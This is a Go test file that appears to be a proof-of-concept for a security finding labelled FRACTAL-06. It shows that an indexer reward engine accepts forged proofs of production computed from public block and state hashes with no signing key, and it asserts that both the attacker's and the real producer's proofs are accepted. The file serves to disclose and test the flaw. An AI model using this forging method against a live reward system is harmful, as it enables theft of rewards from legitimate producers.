package pgdb

import (
	"crypto/sha256"
	"fmt"
	"testing"
)

// PoC for FRACTAL-06: the reward engine accepts a proof of *production* that
// requires no key at all. Every input to the accepted hash is public:
//   - indexerID  : chosen by the attacker (their own registered indexer)
//   - blockHash  : public, from any node / explorer
//   - stateHash  : public, from the state API
// The real producer never signs anything that this path checks.
func TestZZProofOfProductionRequiresNoKey(t *testing.T) {
	// Public chain data for one real indexer block (height 2333511).
	const (
		producerIndexerID = "1761438:1"
		attackerIndexerID = "2999999:7"
		blockHash         = "ecad53d1909aff3109175920faadd5427945cfaa0d8efc1be5cab88832b6e517"
		stateHash         = "0000000000000000000000000000000000000000000000000000000000000000"
	)

	// The attacker computes the accepted hash from public data only.
	forged := computeStakeProofHash(attackerIndexerID, blockHash, stateHash)
	fmt.Printf("forged prove_data_hash = %s (no private key used)\n", forged)
	fmt.Printf("sha256(\"%s:%s:%s\") = %x\n",
		attackerIndexerID, blockHash, stateHash,
		sha256.Sum256([]byte(attackerIndexerID+":"+blockHash+":"+stateHash)))

	proofs := []StakeProof{
		{IndexerID: attackerIndexerID, ProveBlockHeight: 2333511, ProveDataHash: forged,
			TxID: "attacker-proof", Height: 2333520, TxIdx: 1},
		{IndexerID: producerIndexerID, ProveBlockHeight: 2333511,
			ProveDataHash: computeStakeProofHash(producerIndexerID, blockHash, stateHash),
			TxID:         "producer-proof", Height: 2333512, TxIdx: 2},
	}

	valid, updates, err := resolveStakeProofValidity(proofs, blockHash, stateHash, StakeProofValidityRules{})
	if err != nil {
		t.Fatalf("resolveStakeProofValidity error: %v", err)
	}
	for _, p := range valid {
		fmt.Printf("ACCEPTED indexer=%s txid=%s status=%d\n", p.IndexerID, p.TxID, updates[p.TxID].status)
	}
	if len(valid) != 2 {
		t.Fatalf("expected both the attacker proof and the producer proof to be accepted, got %d", len(valid))
	}
}
